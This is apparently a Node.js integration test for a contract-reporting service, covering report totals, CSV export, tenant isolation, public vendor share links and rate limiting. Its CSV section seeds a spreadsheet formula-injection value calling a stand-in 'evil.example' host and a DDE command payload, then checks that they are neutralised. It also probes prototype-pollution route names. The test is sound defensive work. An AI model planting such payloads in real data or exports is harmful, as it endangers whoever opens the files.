"use strict";
/**
 * Contract Reports + vendor statement share links. Real DB, real admin auth and
 * guard, throwaway tenants 999950 to 999959 only, everything removed in finally.
 * Tenant 1 is never written; this file does not read it either.
 *
 *   1. every report type answers 200, its totals equal the sum of its rows,
 *      and the figures match the seeded money by hand
 *   2. period, as-on date, vendor, pay type and overdue-days filters
 *   3. CSV for every type (headers first, a Total row, sections for TDS)
 *   4. bad requests: unknown type, no vendor, bad dates, bad days
 *   5. guard: a role without Contract Management is refused; another
 *      tenant's admin gets 404 on this contract's reports and links
 *   6. shares: create (token, path, expiry, day cap), public read, view count,
 *      list, revoke then 404, expired 404, unknown and malformed 404
 *   7. a share never shows another vendor's rows, UTRs or any margin
 *   8. a link row pointing at another tenant's contract is refused
 *   9. the public per-IP limit answers 429 past its ceiling
 *
 *   node src/test-gov-reports.js
 */
process.env.DOC_STORAGE = "local";
require("./env");
const express = require("express");
const jwt = require("jsonwebtoken");
const { sequelize, models } = require("./db");

const SECRET = process.env.JWT_SECRET || "change-me-local-only";
const RUN = Date.now().toString(36);
const TIDS = [999950, 999951, 999952, 999953, 999954, 999955, 999956, 999957, 999958, 999959];
const TA = 999950, TB = 999951;

let passed = 0;
const assert = (c, m) => { if (!c) throw new Error("ASSERT FAILED: " + m); passed++; };
const near = (a, b) => Math.abs(Number(a) - Number(b)) < 0.011;

async function cleanup() {
  const w = { where: { tenant_id: TIDS } };
  for (const m of ["gov_report_shares", "gov_payouts", "gov_invoices", "gov_cycles", "gov_contract_vendors",
    "gov_contracts", "customers", "drivers", "vendors", "role_grants", "roles", "entitlements", "tenant_settings", "admin_users"]) {
    if (models[m]) await models[m].destroy(w).catch(() => {});
  }
  await models.tenants.destroy({ where: { id: TIDS } }).catch(() => {});
}

async function seedTenant(tid, label) {
  await models.tenants.create({ id: tid, name: `Rep Test ${label}`, slug: `rep-test-${tid}-${RUN}`, workspaces: ["gov_contracts"], status: 1 });
  const owner = await models.roles.create({ tenant_id: tid, key: "owner", label: "Owner", is_admin: 1, status: 1 });
  const viewer = await models.roles.create({ tenant_id: tid, key: "viewer", label: "Viewer", is_admin: 0, status: 1 });
  const admin = await models.admin_users.create({ tenant_id: tid, name: `Owner ${label}`, email: `rep.owner.${tid}.${RUN}@test.local`, password_hash: "x", role: "org_owner", role_key: "owner", status: 1 });
  const view = await models.admin_users.create({ tenant_id: tid, name: `Viewer ${label}`, email: `rep.viewer.${tid}.${RUN}@test.local`, password_hash: "x", role: "ops_manager", role_key: "viewer", status: 1 });
  const tok = (u, role) => jwt.sign({ id: u.id, email: u.email, name: u.name, role, tid }, SECRET, { expiresIn: "1h" });
  return { owner, viewer, ownerToken: tok(admin, "org_owner"), viewerToken: tok(view, "ops_manager") };
}

async function main() {
  await sequelize.authenticate();
  await cleanup(); // leftovers from an interrupted run
  const app = express();
  app.use(express.json());
  const share = require("./routes/share");
  app.use("/duty/share", share);
  app.use("/admin/v1", require("./routes/admin")); // real sign-in + guard
  const server = app.listen(0);
  const root = `http://127.0.0.1:${server.address().port}`;
  const raw = async (m, p, b, token) => {
    const r = await fetch(root + p, { method: m, headers: { "Content-Type": "application/json", ...(token ? { Authorization: `Bearer ${token}` } : {}) }, body: b ? JSON.stringify(b) : undefined });
    const text = await r.text();
    let json; try { json = JSON.parse(text); } catch { json = { text }; }
    return { status: r.status, json, text, headers: r.headers };
  };

  try {
    // ── seed ───────────────────────────────────────────────────────────────
    const A = await seedTenant(TA, "Alpha");
    const B = await seedTenant(TB, "Beta");
    const dept = await models.customers.create({ tenant_id: TA, name: "Test Railway Division", segment: "government" });
    const drv = await models.drivers.create({ tenant_id: TA, name: "Ramesh Vendor", phone_number: "98250 11111" });
    const A1 = await models.gov_contracts.create({ tenant_id: TA, gemc_no: `GEMC-TEST-${RUN}-A1`, customer_id: dept.id, city: "Rajkot", monthly_rate: 100000 });
    const B1 = await models.gov_contracts.create({ tenant_id: TB, gemc_no: `GEMC-TEST-${RUN}-B1`, city: "Surat", monthly_rate: 50000 });
    const cy = {};
    for (const [k, label] of [["c0", "Jan 2026"], ["c1", "Apr 2026"], ["c2", "May 2026"], ["c3", "Jun 2026"]]) {
      cy[k] = await models.gov_cycles.create({ tenant_id: TA, contract_id: A1.id, month_label: label, status: "invoiced", source: "manual" });
    }
    const inv = {};
    const mkInv = (k, c, no, date, received, receivedOn) => models.gov_invoices.create({
      tenant_id: TA, contract_id: A1.id, cycle_id: c.id, invoice_no: no, invoice_date: date,
      gross: 100000, it_tds: 2000, gst_tds: 2000, net: 96000, received, received_on: receivedOn, status: "raised", source: "manual",
    }).then((r) => { inv[k] = r; });
    await mkInv("i0", cy.c0, "TA-INV-0", "2026-02-01", null, null);
    await mkInv("i1", cy.c1, "TA-INV-1", "2026-05-02", 96000, "2026-06-20");
    await mkInv("i2", cy.c2, "TA-INV-2", "2026-06-03", 50000, "2026-07-10");
    await mkInv("i3", cy.c3, "TA-INV-3", "2026-07-02", null, null);
    const pay = (c, i, party, type, amount, tds, paidOn, utr, extra = {}) => models.gov_payouts.create({
      tenant_id: TA, contract_id: A1.id, cycle_id: c.id, invoice_id: i.id, party_name: party, pay_type: type,
      amount, tds_pct: 1, tds_amount: tds, net_paid: Math.round((amount - (tds || 0)) * 100) / 100, paid_on: paidOn, utr, source: "manual", ...extra,
    });
    const V1 = "Ramesh Vendor", V2 = "Suresh Other Vendor";
    await pay(cy.c1, inv.i1, V1, "core", 40000, 400, "2026-05-10", "UTRA1", { driver_id: drv.id });
    await pay(cy.c2, inv.i2, V1, "core", 40000, 400, "2026-06-12", "UTRA2", { driver_id: drv.id });
    await pay(cy.c3, inv.i3, V1, "salary_advance", 20000, null, null, null, { driver_id: drv.id });
    await pay(cy.c1, inv.i1, V2, "core", 30000, 300, "2026-05-11", "UTRB1");
    await pay(cy.c2, inv.i2, V2, "core", 31234, 312.34, "2026-06-13", "UTRB2");
    await pay(cy.c2, inv.i2, V1, "penalty", 1500, null, "2026-06-15", null, { driver_id: drv.id });
    await models.gov_contract_vendors.create({ tenant_id: TA, contract_id: A1.id, name: V1, vehicle_no: "GJ03 AB 1234", from_date: "2026-01-01", agreed_amount: 45000 });
    // tenant B: one invoice of its own
    const bcy = await models.gov_cycles.create({ tenant_id: TB, contract_id: B1.id, month_label: "May 2026", status: "invoiced", source: "manual" });
    await models.gov_invoices.create({ tenant_id: TB, contract_id: B1.id, cycle_id: bcy.id, invoice_no: "TB-INV-1", invoice_date: "2026-05-05", gross: 50000, it_tds: 1000, gst_tds: 1000, status: "raised", source: "manual" });

    const GA = (p) => raw("GET", `/admin/v1/gov/contracts/${A1.id}${p}`, null, A.ownerToken);
    const rep = async (type, qs = "") => {
      const r = await GA(`/reports/${type}${qs ? "?" + qs : ""}`);
      assert(r.status === 200 && r.json.ok, `${type}?${qs} answers 200 (got ${r.status} ${r.json.message || ""})`);
      return r.json;
    };
    const consistent = (t, label) => {
      assert(Array.isArray(t.headers) && Array.isArray(t.rows) && t.totals_row && t.totals_row.length === t.headers.length, `${label}: headers, rows and a totals row of the same width`);
      t.keys.forEach((k, i) => {
        if (!(k in t.totals) || t.totals[k] == null || k === "count") return;
        const s = t.rows.reduce((acc, r) => acc + Number(r[i] || 0), 0);
        assert(near(s, t.totals[k]), `${label}: total ${k} ${t.totals[k]} equals the column sum ${s}`);
        assert(near(t.totals_row[i], t.totals[k]), `${label}: totals row ${k} matches totals`);
      });
      for (const r of t.rows) assert(r.length === t.headers.length, `${label}: every row is as wide as the headers`);
    };
    const col = (t, h) => t.headers.indexOf(h);

    // ── 1. every type: 200, consistent, right figures ─────────────────────
    const types = ["invoiced", "collections", "pending", "overdue", "in-vs-out", "payouts", "vendor-statement", "margin", "tds"];
    const opts = await GA("/reports");
    assert(opts.status === 200 && JSON.stringify(opts.json.types) === JSON.stringify(types), "options list the nine report types");
    const ramesh = opts.json.vendors.find((v) => v.name === V1);
    assert(ramesh && ramesh.phone === "919825011111" && ramesh.has_stint && ramesh.vehicles.includes("GJ03AB1234"), "options: Ramesh with his phone from the driver master, his stint and cab");
    assert(opts.json.vendors.find((v) => v.name === V2 && v.phone === null), "options: a vendor with no known phone has none");
    assert(opts.json.contract.department === "Test Railway Division", "options carry the department");
    // the last-resort phone lookup asks the masters for the missing names only (never the whole master)
    const vendorMaster = await models.vendors.create({ tenant_id: TA, name: "SURESH OTHER VENDOR", phone: "9825022222" });
    const opts2 = await GA("/reports");
    assert(opts2.json.vendors.find((v) => v.name === V2)?.phone === "919825022222", "options: a phone found by name in the vendor master (case blind)");
    await vendorMaster.destroy();

    for (const t of types) {
      const j = await rep(t, t === "vendor-statement" ? `vendor=${encodeURIComponent(V1)}` : "");
      consistent(j, t);
      assert(j.summary && typeof j.summary === "object" && Array.isArray(j.kpis), `${t}: has summary and kpis`);
      assert(j.type === t && j.title, `${t}: says what it is`);
      if (j.sections) j.sections.forEach((s) => consistent(s, `${t}/${s.key}`));
      if (j.detail) consistent(j.detail, `${t}/detail`);
    }

    let j = await rep("invoiced");
    assert(j.rows.length === 4 && j.totals.gross === 400000, "invoiced all time: 4 invoices, 4,00,000");
    j = await rep("invoiced", "from=2026-05-01&to=2026-05-31");
    assert(j.rows.length === 1 && j.rows[0][0] === "TA-INV-1", "invoiced in May 2026: TA-INV-1 only");

    j = await rep("collections");
    assert(j.rows.length === 2 && j.totals.received === 146000, "collections: 2 receipts, 1,46,000");
    assert(j.rows[0][col(j, "Days to collect")] === 49 && j.rows[1][col(j, "Days to collect")] === 37, "days to collect 49 and 37");
    assert(j.summary.avg_days_to_collect === 43, "average days to collect 43");
    j = await rep("collections", "from=2026-07-01&to=2026-07-31");
    assert(j.rows.length === 1 && j.totals.received === 50000, "collections in July: the 50,000 part receipt");

    j = await rep("pending", "to=2026-07-31");
    assert(j.rows.length === 3 && j.totals.pending === 238000, "pending as on 31 Jul 2026: 3 invoices, 2,38,000");
    assert(j.rows[0][0] === "TA-INV-0" && j.rows[0][col(j, "Age (days)")] === 180, "oldest first: TA-INV-0 at 180 days");
    assert(j.summary.not_received.count === 2 && j.summary.short_paid.amount === 46000, "pending split: 2 not received, 46,000 short paid");
    assert(j.period.as_of === "2026-07-31", "pending says its as-on date");
    j = await rep("pending", "to=2026-06-30");
    assert(j.rows.length === 2 && j.totals.pending === 192000, "pending as on 30 Jun 2026: the July receipt not yet in, the July invoice not yet raised");

    j = await rep("overdue", "to=2026-07-31&days=45");
    assert(j.rows.length === 2 && j.totals.pending === 142000, "overdue over 45 days: TA-INV-0 and TA-INV-2, 1,42,000");
    const bk = Object.fromEntries(j.summary.buckets.map((b) => [b.key, b.amount]));
    assert(bk["0-30"] === 96000 && bk["31-60"] === 46000 && bk["61-90"] === 0 && bk["90+"] === 96000, "ageing buckets 96,000 / 46,000 / 0 / 96,000");
    j = await rep("overdue", "to=2026-07-31");
    assert(j.summary.days === 45, "overdue defaults to 45 days");
    j = await rep("overdue", "to=2026-07-31&days=90");
    assert(j.rows.length === 1 && j.rows[0][0] === "TA-INV-0", "overdue over 90 days: TA-INV-0");

    j = await rep("in-vs-out", "to=2026-07-31");
    assert(j.rows.length === 4 && j.totals.invoiced === 400000 && j.totals.expected === 384000 && j.totals.received === 146000 && j.totals.gap === 238000, "invoiced vs received by month: 4 months, gap 2,38,000");

    j = await rep("payouts");
    assert(j.rows.length === 6 && j.totals.amount === 162734, "payouts all time: 6 payments, 1,62,734");
    assert(j.summary.undated === 1, "payouts: one has no paid-on date");
    j = await rep("payouts", `vendor=${encodeURIComponent("ramesh  vendor")}`);
    assert(j.rows.length === 4 && j.totals.amount === 101500, "payouts for Ramesh (name matched case and space blind): 4, 1,01,500");
    j = await rep("payouts", "pay_type=penalty");
    assert(j.rows.length === 1 && j.totals.amount === 1500, "payouts of type penalty: 1,500");
    j = await rep("payouts", "from=2026-06-01&to=2026-06-30");
    assert(j.rows.length === 4, "payouts in June: three dated plus the undated June-cycle advance");

    j = await rep("vendor-statement", `vendor=${encodeURIComponent(V1)}`);
    assert(j.rows.length === 4, "statement: Jan (agreed, nothing paid), Apr, May, Jun");
    assert(j.headers.includes("Penalty"), "statement shows Penalty because one is stored");
    assert(j.totals.agreed === 180000 && j.totals.paid === 100000 && j.totals.tds === 800 && j.totals.penalty === 1500 && j.totals.balance === 78500, "statement: agreed 1,80,000, paid 1,00,000, TDS 800, penalty 1,500, balance 78,500");
    assert(j.detail.rows.length === 4 && j.vehicles.includes("GJ03AB1234"), "statement lists his 4 payments and his cab");
    assert(!JSON.stringify(j).includes("Suresh") && !JSON.stringify(j).includes("UTRB"), "statement has nothing of the other vendor");
    j = await rep("vendor-statement", `vendor=${encodeURIComponent(V1)}&from=2026-05-01&to=2026-05-31`);
    assert(j.rows.length === 1 && j.rows[0][0] === "May 2026" && j.totals.balance === 3500, "statement for May 2026: the May cycle, balance 3,500");

    j = await rep("margin");
    assert(j.rows.length === 4 && j.totals.received === 146000 && j.totals.paid === 162734 && j.totals.margin === -16734, "margin: received 1,46,000, paid 1,62,734, margin -16,734");
    assert(j.summary.loss_cycles === 2, "margin: two cycles below zero");

    j = await rep("tds");
    const sIn = j.sections.find((s) => s.key === "in"), sOut = j.sections.find((s) => s.key === "out");
    assert(sIn.rows.length === 4 && sIn.totals.it_tds === 8000 && sIn.totals.gst_tds === 8000 && sIn.totals.total === 16000, "TDS IN: 4 invoices, IT 8,000 + GST 8,000");
    assert(sOut.rows.length === 4 && near(sOut.totals.tds, 1412.34), "TDS OUT: 4 payments, 1,412.34");
    assert(near(j.totals.total, 17412.34), "TDS register total is IN plus OUT");

    // ── 3. CSV ──────────────────────────────────────────────────────────────
    for (const t of types) {
      const r = await GA(`/reports/${t}?format=csv${t === "vendor-statement" ? `&vendor=${encodeURIComponent(V1)}` : ""}`);
      assert(r.status === 200 && /text\/csv/.test(r.headers.get("content-type") || ""), `${t} CSV is text/csv`);
      assert(/attachment; filename="[A-Za-z0-9._-]+\.csv"/.test(r.headers.get("content-disposition") || ""), `${t} CSV has a safe file name`);
      const lines = r.text.split("\n");
      assert(lines.length >= 2 && lines.some((l) => l.startsWith("Total,")), `${t} CSV has a Total row`);
    }
    let csv = await GA("/reports/tds?format=csv");
    assert(csv.text.startsWith("IN: TDS the department deducted from us") && csv.text.includes("OUT: TDS we withheld from vendors"), "TDS CSV carries both sides");
    csv = await GA("/reports/invoiced?format=csv");
    assert(csv.text.split("\n")[0] === "Invoice no,Invoice date,Cycle,Gross", "invoiced CSV opens with its headers");

    // a text cell that would run as a formula in Excel or Sheets is prefixed with a quote; numbers stay numbers
    const evilName = '=HYPERLINK("https://evil.example/"&A1,"open")';
    const evilUtr = "+cmd|' /C calc'!A0";
    const evil = await pay(cy.c2, inv.i2, evilName, "core", 10, 0.1, "2026-06-16", evilUtr);
    csv = await GA("/reports/payouts?format=csv");
    assert(csv.status === 200 && csv.text.includes(`"'=HYPERLINK(""https://evil.example/""&A1,""open"")"`), "payouts CSV: a =formula party name is quoted with a leading apostrophe");
    assert(!/(^|,)=HYPERLINK/m.test(csv.text), "payouts CSV: no cell opens with =");
    assert(csv.text.includes(",'+cmd|' /C calc'!A0,") && !csv.text.includes(",+cmd|"), "payouts CSV: a +DDE UTR is quoted with a leading apostrophe");
    for (const line of csv.text.split("\n")) for (const cell of line.split(",")) assert(!/^[=+@\t\r]/.test(cell) && !/^-[^0-9]/.test(cell), `payouts CSV: no cell opens with a formula character (${cell.slice(0, 20)})`);
    csv = await GA("/reports/vendor-statement?format=csv&vendor=" + encodeURIComponent(evilName));
    assert(csv.status === 200 && csv.text.includes(",'+cmd|' /C calc'!A0") && !csv.text.includes(",+cmd|"), "vendor statement CSV (its payments table) quotes the UTR too");
    csv = await GA("/reports/tds?format=csv");
    assert(csv.text.includes(",'=HYPERLINK") || csv.text.includes(`"'=HYPERLINK`), "TDS register CSV quotes the party name too");
    assert(!/(^|,)=HYPERLINK/m.test(csv.text), "TDS register CSV: no cell opens with =");
    await evil.destroy();
    csv = await GA("/reports/margin?format=csv");
    assert(/,-16734(,|\r?\n|$)/.test(csv.text), "margin CSV: a negative amount stays a plain number");
    csv = await GA("/reports/payouts?format=csv");
    assert(!csv.text.includes("HYPERLINK"), "the formula party is gone again");

    // ── 4. bad requests ────────────────────────────────────────────────────
    assert((await GA("/reports/nope")).status === 404, "unknown report type is 404");
    // names that live on Object.prototype are not reports either: 404 in plain words, never a dump of the context
    for (const bad of ["constructor", "toString", "hasOwnProperty", "__proto__", "valueOf"]) {
      const x = await GA(`/reports/${bad}`);
      assert(x.status === 404 && /unknown report/i.test(x.json.message || ""), `/reports/${bad} is 404 Unknown report (got ${x.status})`);
      assert(!("cycles" in x.json) && !("invoices" in x.json) && !("payouts" in x.json) && !x.text.includes("TA-INV"), `/reports/${bad} dumps nothing`);
    }
    for (const bad of ["constructor", "toString", "__proto__"]) {
      assert((await GA(`/reports/payouts?pay_type=${bad}`)).status === 400, `pay_type ${bad} is 400`);
    }
    assert((await GA("/reports/vendor-statement")).status === 400, "statement with no vendor is 400");
    assert((await GA("/reports/invoiced?from=2026-13-01")).status === 400, "an impossible date is 400");
    assert((await GA("/reports/invoiced?from=2026-06-01&to=2026-05-01")).status === 400, "from after to is 400");
    assert((await GA("/reports/overdue?days=0")).status === 400, "overdue days 0 is 400");
    assert((await GA("/reports/payouts?pay_type=bonus")).status === 400, "unknown pay type is 400");

    // ── 5. guard and tenant walls ──────────────────────────────────────────
    let r = await raw("GET", `/admin/v1/gov/contracts/${A1.id}/reports/invoiced`, null, A.viewerToken);
    assert(r.status === 403, `a role without Contract Management is refused (got ${r.status})`);
    r = await raw("GET", `/admin/v1/gov/contracts/${A1.id}/reports/invoiced`, null, B.ownerToken);
    assert(r.status === 404, "another tenant's admin cannot read this contract's reports");
    r = await raw("GET", `/admin/v1/gov/contracts/${A1.id}/reports`, null, B.ownerToken);
    assert(r.status === 404, "nor its report options");
    r = await raw("GET", `/admin/v1/gov/contracts/${B1.id}/reports/invoiced`, null, B.ownerToken);
    assert(r.status === 200 && r.json.rows.length === 1 && r.json.rows[0][0] === "TB-INV-1", "tenant B reads its own contract, and only its own invoice");

    // ── 6. shares ──────────────────────────────────────────────────────────
    const SA = (m, p, b, token = A.ownerToken) => raw(m, `/admin/v1/gov/contracts/${A1.id}/shares${p}`, b, token);
    r = await SA("POST", "", { vendor: "RAMESH vendor" });
    assert(r.status === 200 && /^[a-f0-9]{32}$/.test(r.json.token), "share: a 32-hex token");
    assert(r.json.url_path === `/s/${r.json.token}`, "share: url_path is /s/<token>");
    const exp = new Date(r.json.expires_at).getTime();
    assert(Math.abs(exp - (Date.now() + 30 * 86400000)) < 120000, "share: valid 30 days by default");
    assert(r.json.share.vendor_name === V1, "share: stored under the vendor's own payout name");
    const tok1 = r.json.token, id1 = r.json.share.id;
    r = await SA("POST", "", { vendor: V1, days: 500 });
    assert(Math.abs(new Date(r.json.expires_at).getTime() - (Date.now() + 90 * 86400000)) < 120000, "share: days capped at 90");
    r = await SA("POST", "", { vendor: V1, days: 7, from: "2026-05-01", to: "2026-05-31" });
    assert(Math.abs(new Date(r.json.expires_at).getTime() - (Date.now() + 7 * 86400000)) < 120000, "share: 7 days when asked");
    const tokMay = r.json.token;
    assert((await SA("POST", "", { vendor: "Nobody Known" })).status === 400, "share: an unknown vendor is refused");
    assert((await SA("POST", "", { vendor: V1, from: "2026-06-01", to: "2026-05-01" })).status === 400, "share: a backwards period is refused");
    r = await SA("POST", "", { vendor: V2 });
    const tokV2 = r.json.token;

    const pub = (t) => raw("GET", `/duty/share/${t}`);
    r = await pub(tok1);
    assert(r.status === 200 && r.json.ok, "public: the link opens without signing in");
    const st = r.json.statement;
    assert(st.vendor === V1 && st.rows.length === 4 && st.totals.balance === 78500 && st.payments.rows.length === 4, "public: Ramesh's statement, 4 cycles, balance 78,500, 4 payments");
    assert(st.contract.ref === A1.gemc_no && st.contract.department === "Test Railway Division", "public: contract and department named");
    assert(r.json.brand && r.json.brand.name === "Rep Test Alpha", "public: the operator's brand");
    assert(r.json.generated_at && r.json.expires_at, "public: generated and valid-until dates");
    const body = r.text;
    assert(!body.includes("Suresh") && !body.includes("UTRB") && !/margin/i.test(body), "public: no other vendor, no other UTR, no margin anywhere");
    assert(!body.includes("monthly_rate") && !body.includes("96000") && !/gross/i.test(body) && !body.includes("TA-INV"), "public: no contract rate, department receipts or invoices");
    assert(st.payments.totals_row[5] === st.totals.net_paid, "public: the payments' net paid agrees with the statement");
    // figures only: the office's notes and KPI sub-texts never reach the vendor's page
    assert(!("notes" in st) && !("kpis" in st), "public: no notes and no kpis on the statement");
    assert(!/stint|not recorded|Add it on|agreement dates/i.test(body), "public: no office-facing wording anywhere in the answer");
    assert(Object.keys(st).sort().join(",") === "contract,headers,payments,period,rows,totals,totals_row,types,vehicles,vendor", `public: exactly the figures, vehicles, contract and dates (${Object.keys(st).sort().join(",")})`);
    assert(r.headers.get("cache-control") === "no-store", "public: never cached");
    await pub(tok1);
    const row1 = await models.gov_report_shares.findByPk(id1);
    assert(row1.view_count === 2 && row1.last_viewed_at, "public: views counted (2) and last view stamped");

    r = await pub(tokV2);
    assert(r.status === 200 && r.json.statement.vendor === V2 && !r.text.includes("Ramesh") && !r.text.includes("UTRA"), "public: the other vendor's link shows only him");
    r = await pub(tokMay);
    assert(r.status === 200 && r.json.statement.rows.length === 1 && r.json.statement.rows[0][0] === "May 2026" && r.json.statement.period.from === "2026-05-01", "public: a May link shows only May");

    r = await SA("GET", "");
    assert(r.status === 200 && r.json.shares.length === 4 && r.json.shares.every((s) => s.status === "active" && s.url_path), "list: four active links with their paths");
    r = await SA("GET", `?vendor=${encodeURIComponent(V2)}`);
    assert(r.json.shares.length === 1 && r.json.shares[0].vendor_name === V2, "list: filtered to one vendor");

    // another tenant cannot list, make or stop links on this contract
    assert((await SA("GET", "", null, B.ownerToken)).status === 404, "tenant B cannot list A's links");
    assert((await SA("POST", "", { vendor: V1 }, B.ownerToken)).status === 404, "tenant B cannot make a link on A's contract");
    assert((await SA("DELETE", `/${id1}`, null, B.ownerToken)).status === 404, "tenant B cannot stop A's link");
    r = await raw("DELETE", `/admin/v1/gov/contracts/${B1.id}/shares/${id1}`, null, B.ownerToken);
    assert(r.status === 404, "nor through its own contract's path");
    assert((await pub(tok1)).status === 200, "A's link still works after B's attempts");

    r = await SA("DELETE", `/${id1}`);
    assert(r.status === 200 && r.json.share.status === "stopped", "revoke: stopped");
    r = await pub(tok1);
    assert(r.status === 404 && /stopped/i.test(r.json.message), "revoked link answers 404 in plain words");
    r = await SA("GET", "");
    assert(r.json.shares.find((s) => s.id === id1).url_path === null, "a stopped link no longer lists its path");

    const mayRow = await models.gov_report_shares.findOne({ where: { token: tokMay } });
    await mayRow.update({ expires_at: new Date(Date.now() - 60000) });
    r = await pub(tokMay);
    assert(r.status === 404 && /expired/i.test(r.json.message), "expired link answers 404 in plain words");
    assert((await pub("0123456789abcdef0123456789abcdef")).status === 404, "an unknown token is 404");
    assert((await pub("not-a-token")).status === 404, "a malformed token is 404");

    // ── 8. a link row that points across tenants is refused ────────────────
    const forged = "f".repeat(32);
    await models.gov_report_shares.create({ tenant_id: TB, contract_id: A1.id, kind: "vendor-statement", vendor_name: V1, token: forged, expires_at: new Date(Date.now() + 86400000) });
    r = await pub(forged);
    assert(r.status === 404 && !r.text.includes("Ramesh"), "a token whose tenant does not own the contract is refused");

    // ── 9. per-IP limit ────────────────────────────────────────────────────
    share.limiter.reset();
    let last = null;
    for (let k = 0; k < share.limiter.MAX_HITS; k++) last = await pub("0123456789abcdef0123456789abcdef");
    assert(last.status === 404, "up to the ceiling the link answers normally");
    last = await pub(tokV2);
    assert(last.status === 429, "past the ceiling the public link answers 429");
    share.limiter.reset();
    assert((await pub(tokV2)).status === 200, "after the window resets it opens again");

    console.log(`[test-gov-reports] ok: ${passed} checks passed`);
  } finally {
    server.close();
    await cleanup();
    const left = await models.gov_report_shares.count({ where: { tenant_id: TIDS } });
    if (left) console.error(`[test-gov-reports] cleanup left ${left} share rows`);
    await sequelize.close();
  }
}

main().catch((e) => { console.error("\n[test-gov-reports] FAILED:", e.message); process.exit(1); });
